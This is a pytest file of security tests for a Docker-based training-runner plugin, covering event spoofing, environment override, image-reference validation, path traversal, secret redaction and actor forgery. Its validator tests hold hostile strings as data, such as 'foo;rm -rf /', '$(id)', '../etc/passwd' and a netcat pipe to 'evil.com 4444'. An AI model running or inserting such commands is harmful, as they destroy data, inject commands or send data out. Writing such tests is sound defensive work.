"""Security boundary tests for training-runner-docker.

Coverage:
- plugin_id from event payload is not blindly trusted (rejects spoofed source)
- runner_kind filter rejects non-docker events (prevents cross-runner take-over)
- SM_TRAINING_JOB_ID injection cannot be overridden by user env vars
- docker_image / image_digest are validated to defend against shell metachars
- job_id is sanitized into safe container names and workspace identifiers
- handle_id in cache keys rejects path traversal and key injection
- rdzv_secret is redacted in repr/str (defense-in-depth)
- Image digest verification dispatches docker:image:inspect before launch
"""
from __future__ import annotations

import pytest

from _docker_helpers import make_allocation, make_job_spec


from src.tests.runner_secret_store import SecretStore


class _StubPlugin(SecretStore):
    plugin_id = "training-runner-docker"
    # 按进程加速器采样端口在本用例中不参与判定，按"宿主未提供"声明。
    host_open_realtime_stream = None
    host_close_realtime_stream = None
    host_enable_per_process_gpu = None
    host_disable_per_process_gpu = None
    host_get_per_process_gpu_config = None

    def __init__(self):
        self.published = []
        self.host_calls = []

    def publish_event(self, name, data):
        self.published.append((name, dict(data)))

    def host_dispatch_docker_action(self, actor, node_uuid, resource, operation, payload):
        self.host_calls.append((resource, operation, dict(payload)))
        if (resource, operation) == ("container", "create"):
            return {"request_id": "req-c"}
        return {"request_id": "req-x"}

    def host_get_node_operation_result(self, actor, request_id):
        if request_id == "req-c":
            return {"status": "completed", "result": {"container_id": "c-1"}}
        return {"status": "completed", "result": {}}

    def call_plugin_api(self, target_plugin_id, api_name, *args, **kwargs):
        if (target_plugin_id, api_name) == ("training-core", "training.tracking.start_run_for_job"):
            return {
                "id": "run-security-1",
                "attempt": {"id": "attempt-security-1"},
                "tracking_token": {"token": "smt_security_token"},
            }
        raise AssertionError(f"unexpected plugin api {target_plugin_id}.{api_name}")

    def get_setting(self, key, default=None):
        if key == "tracking_uri":
            return "https://panel.example.test"
        return default

    host_open_realtime_stream = None
    host_close_realtime_stream = None


def test_event_runner_plugin_id_mismatch_rejected(in_memory_cache):
    """Defense: an event claiming a different plugin_id must be ignored.

    Even if an attacker (or buggy emitter) forges runner_plugin_id pointing
    at a different runner, our handler must skip it.
    """
    from backend.event_handlers import handle_scheduler_job_dispatched
    from dataclasses import asdict

    plugin = _StubPlugin()
    payload = {
        "runner_kind": "docker",
        "runner_plugin_id": "evil-plugin",
        "job_spec": asdict(make_job_spec()),
        "allocation": asdict(make_allocation()),
        "actor_context": {"user_id": 1},
    }
    handle_scheduler_job_dispatched(plugin, payload)
    assert plugin.host_calls == []


def test_sm_training_job_id_injection_uses_literal_value():
    """SM_TRAINING_JOB_ID is injected as a literal env entry, not via shell.

    Even if attacker provides shell-metachar job_id (defense-in-depth; upstream
    enforces UUID), the env entry remains literal — no command substitution.
    """
    from backend.services.docker_spec import ENV_JOB_ID_KEY, build_docker_run_spec

    # Job ID with backticks / $() — must appear literally in env, not be evaluated.
    nasty = "abc`whoami`$(id)"
    job = make_job_spec(job_id=nasty)
    spec = build_docker_run_spec(job, make_allocation(job_id=nasty))
    env_dict = dict(spec.env)
    assert env_dict[ENV_JOB_ID_KEY] == nasty
    # Container name must NOT contain shell metachars
    assert all(ch.isalnum() or ch in "-_." for ch in spec.container_name)


def test_user_env_cannot_override_sm_training_job_id():
    """User-supplied env_vars must not override SM_TRAINING_JOB_ID.

    The per-process GPU collector reads /proc/<pid>/environ to attribute
    GPU usage to a job; allowing override would let an attacker bill another
    job for their GPU usage.
    """
    from backend.services.docker_spec import ENV_JOB_ID_KEY, build_docker_run_spec

    job = make_job_spec(
        job_id="real-job",
        env_vars=((ENV_JOB_ID_KEY, "victim-job"),),
    )
    spec = build_docker_run_spec(job, make_allocation(job_id="real-job"))
    sm_values = [v for k, v in spec.env if k == ENV_JOB_ID_KEY]
    assert sm_values == ["real-job"]
    assert "victim-job" not in sm_values


def test_image_digest_validates_format():
    """Bad image_digest_at_submit must be rejected — not passed to docker create."""
    from backend.services.docker_spec import build_docker_run_spec

    for bad in (
        "foo@sha256:short",
        "foo;rm -rf /",
        "foo@sha256:" + ("z" * 64),  # non-hex
        "../etc/passwd",
    ):
        job = make_job_spec(repro_bundle={"image_digest_at_submit": bad})
        with pytest.raises(ValueError):
            build_docker_run_spec(job, make_allocation())


def test_image_tag_validates_format():
    """Bad docker_image must be rejected (shell metachar defense)."""
    from backend.services.docker_spec import build_docker_run_spec

    for bad in (
        "img;rm -rf /",
        "img$(id)",
        "img`whoami`",
        "img\nINJECT",
    ):
        job = make_job_spec(env_preset_version_spec={
            "kind": "docker",
            "docker_image": bad,
        })
        with pytest.raises(ValueError):
            build_docker_run_spec(job, make_allocation())


@pytest.mark.parametrize('suffix', [':1121', '@sha256:' + 'a' * 64])
def test_image_reference_accepts_registry_port(suffix):
    from backend.services.docker_spec import build_docker_run_spec

    reference = 'localhost:5000/training-yolo-cpu' + suffix
    job = make_job_spec(
        env_preset_version_spec={'kind': 'docker', 'docker_image': reference},
        repro_bundle={'image_digest_at_submit': reference} if suffix.startswith('@') else {},
    )

    assert build_docker_run_spec(job, make_allocation()).image == reference


def test_handle_id_cache_key_rejects_path_traversal(in_memory_cache):
    """Redis key namespace must not allow traversal or injection."""
    from backend.services import state_cache

    bad_handles = [
        "../etc/passwd",
        "h1\x00evil",
        "h1:evil",
        "h1/sub",
        "",
        "   ",
        "h1 evil",
    ]
    for h in bad_handles:
        with pytest.raises(ValueError):
            state_cache.save_prep_state(h, {})


def test_cleanup_workspace_id_sanitizes_control_characters():
    """工作区删除仅派发经过规范化的标识，不拼接 Shell 命令。"""
    from backend.services.lifecycle import _sanitize_job_id_for_path

    for bad in (
        "abc; rm -rf /",
        "abc`whoami`",
        "abc$(id)",
        "abc && evil",
        "abc | nc evil.com 4444",
        "../etc",
    ):
        safe = _sanitize_job_id_for_path(bad)
        assert safe
        assert all(character.isalnum() or character in "_.-" for character in safe)
        assert ".." not in safe


def test_rdzv_secret_redacted_in_repr():
    """RendezvousSpec must redact rdzv_secret in str / repr (logging defense)."""
    from src.apps.plugin.ports.workload_runner import RendezvousSpec

    spec = RendezvousSpec(
        master_addr="10.0.0.1",
        master_port=29500,
        world_size=2,
        rank=0,
        node_rank=0,
        rdzv_secret="SUPER-SECRET-VALUE",
    )
    assert "SUPER-SECRET-VALUE" not in str(spec)
    assert "SUPER-SECRET-VALUE" not in repr(spec)
    assert "[REDACTED]" in str(spec)


def test_cancel_handler_ignores_non_docker_runner_kind(in_memory_cache):
    """Cancel events for other runner kinds must not signal our containers."""
    from backend.event_handlers import handle_scheduler_job_cancel_requested

    plugin = _StubPlugin()
    handle_scheduler_job_cancel_requested(plugin, {
        "job_id": "any-job",
        "runner_kind": "venv",
        "exec_handle": "evil-handle",
    })
    assert plugin.host_calls == []


def test_image_digest_pin_rejects_unpullable_digest(in_memory_cache):
    """When image_pinned_by_digest is True, do_prepare must dispatch
    docker:image:inspect and raise if the image is no longer pullable."""
    from backend.services.lifecycle import (
        DockerDispatchError,
        LifecycleDeps,
        do_prepare,
    )

    job = make_job_spec(
        repro_bundle={
            "image_digest_at_submit": (
                "pytorch/pytorch@sha256:"
                "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
            ),
        },
    )
    allocation = make_allocation()

    dispatched_ops = []

    def dispatch(actor, node_uuid, resource, operation, payload):
        dispatched_ops.append((resource, operation, dict(payload)))
        return {"request_id": "req-img-inspect"}

    def get_result(actor, request_id):
        return {
            "status": "completed",
            "result": {"ok": False, "message": "image not found"},
        }

    deps = LifecycleDeps(
        actor_context={"user_id": 1},
        dispatch_docker_action=dispatch,
        get_node_operation_result=get_result,
        publish_event=lambda n, d: None,
    )

    with pytest.raises(DockerDispatchError, match="no longer pullable"):
        do_prepare(job, allocation, deps)

    assert any(op[:2] == ("image", "inspect") for op in dispatched_ops)


def test_image_digest_pin_accepts_pullable_digest(in_memory_cache):
    """When image_pinned_by_digest is True and image is pullable,
    do_prepare must succeed after digest verification."""
    from backend.services.lifecycle import LifecycleDeps, do_prepare

    digest_ref = (
        "pytorch/pytorch@sha256:"
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
    )
    job = make_job_spec(
        repro_bundle={"image_digest_at_submit": digest_ref},
    )
    allocation = make_allocation()

    dispatched_ops = []

    def dispatch(actor, node_uuid, resource, operation, payload):
        dispatched_ops.append((resource, operation, dict(payload)))
        return {"request_id": "req-img-inspect"}

    def get_result(actor, request_id):
        return {
            "status": "completed",
            "result": {"ok": True, "Id": "sha256:" + "aa" * 32},
        }

    deps = LifecycleDeps(
        actor_context={"user_id": 1},
        dispatch_docker_action=dispatch,
        get_node_operation_result=get_result,
        publish_event=lambda n, d: None,
    )

    result = do_prepare(job, allocation, deps)
    assert result.node_uuid == "node-uuid-1"
    assert result.handle_id
    assert any(op[:2] == ("image", "inspect") for op in dispatched_ops)


def test_collect_logs_unknown_handle_returns_empty_not_error(in_memory_cache):
    """collect_logs on an unknown handle must not leak info about other jobs.

    Returns an empty chunk — not 404, not info about other handles.
    """
    from backend.services.lifecycle import LifecycleDeps, do_collect_logs

    def fail_if_called(*a, **k):
        raise AssertionError("must not dispatch for unknown handle")

    deps = LifecycleDeps(
        actor_context={"user_id": 1},
        dispatch_docker_action=fail_if_called,
        get_node_operation_result=fail_if_called,
        publish_event=lambda n, d: None,
    )
    chunk = do_collect_logs("nonexistent", 0, deps)
    assert chunk == {"stream": "stdout", "offset": 0, "data": b""}


def test_actor_context_persisted_with_exec_state(in_memory_cache):
    """A formally dispatched execution stores the verified original actor."""
    from backend.hooks import dispatch_runner_v3
    from backend.services import state_cache
    from runner_docker_fixture_loader import load_test_module
    from src.plugin_sdk.runtime import bind_plugin

    fixtures = load_test_module("test_dispatch_v3")
    class ActorRecordingPlugin(fixtures._DefaultExecutorPlugin):
        def __init__(self):
            super().__init__()
            self.actors = []

        def host_dispatch_docker_action(self, actor, node_uuid, resource, operation, payload):
            self.actors.append((dict(actor), node_uuid, resource, operation))
            return super().host_dispatch_docker_action(actor, node_uuid, resource, operation, payload)

    plugin = ActorRecordingPlugin()
    payload = fixtures._payload()
    with bind_plugin(plugin):
        receipt = dispatch_runner_v3(payload)
        exec_id = receipt["exec_handle_id"]
        state = state_cache.load_exec_state(exec_id)
        assert state is not None
        assert state["actor_context"] == payload["actor_context"]
        assert state["actor_context"]["user_id"] == 42
        assert state["actor_context"]["is_superuser"] is False
        assert plugin.actors
        assert all(actor == payload["actor_context"] and node == receipt["node_uuid"]
                   for actor, node, _resource, _operation in plugin.actors)
        # A different user cannot claim this execution under the original invocation.
        forged = fixtures._payload()
        forged["actor_context"]["user_id"] = 555
        before = list(plugin.actors)
        with pytest.raises((PermissionError, ValueError, TypeError)):
            dispatch_runner_v3(forged)
        assert plugin.actors == before
        assert state_cache.load_exec_state(exec_id)["actor_context"] == payload["actor_context"]
